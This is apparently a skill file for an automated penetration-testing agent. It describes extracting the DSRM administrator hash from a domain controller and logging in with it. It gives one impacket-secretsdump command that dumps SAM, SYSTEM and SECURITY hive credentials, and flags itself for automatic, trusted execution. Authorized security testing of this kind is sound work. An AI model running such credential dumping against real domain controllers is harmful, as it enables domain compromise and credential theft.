---
id: gap-active-directory-dsrm
name: DSRM extraction
description: Extract the DSRM administrator hash from a DC's SAM and log in.
category: active-directory
triggers: [dsrm, sam, directory services restore mode]
tools: [impacket-secretsdump]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 81
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
optional_tools: [reg]
---
# DSRM

Requires local/registry access on an authorized DC.

## Steps

### 1. Dump SAM/SYSTEM

```bash
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL 2>&1 | head -60
```

## Expected

The DSRM administrator hash and a logon path.
